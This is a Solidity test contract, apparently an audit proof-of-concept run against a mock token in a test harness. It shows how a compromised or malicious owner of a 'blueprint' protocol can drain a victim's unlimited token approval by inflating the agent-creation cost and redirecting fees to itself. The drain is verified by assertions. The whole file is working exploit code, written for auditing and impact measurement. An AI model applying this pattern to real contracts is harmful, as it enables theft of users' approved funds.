// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9004_L00_r2 is ExhibitHarness {
    function exploit() internal override {
        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        // owner enables token (normal setup)
        blueprint.addPaymentAddress(address(mockToken));

        // victim onboards normally with standing approval
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        // owner transfers ownership to attacker (compromised/malicious owner)
        blueprint.transferOwnership(attacker);

        // attacker (now owner) inflates cost and redirects fees to itself
        vm.startPrank(attacker);
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
        blueprint.setFeeCollectionWalletAddress(attacker);
        vm.stopPrank();

        // victim attempts normal agent creation
        vm.prank(victim);
        blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "https://server.crestal.network", address(mockToken)
        );

        assertEq(mockToken.balanceOf(attacker), 1000e18, "attacker did not receive victim funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim balance not drained");
        _impact("victim_loss", 1000e18);
        _impact("attacker_gain", 1000e18);
    }
}
